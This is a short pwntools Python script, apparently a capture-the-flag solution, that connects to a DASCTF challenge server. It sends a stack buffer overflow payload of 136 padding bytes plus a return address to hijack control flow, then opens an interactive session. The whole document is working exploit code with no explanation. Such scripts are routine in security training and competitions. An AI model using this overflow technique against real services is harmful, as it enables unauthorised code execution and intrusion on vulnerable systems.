from pwn import*
p=remote("8985e3d981fca9352110d8b3.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="8985e3d981fca9352110d8b3.tcp-ctf2.dasctf.com")
payload=b'A'*136+p64(0x400596)
p.sendline(payload)
p.interactive()
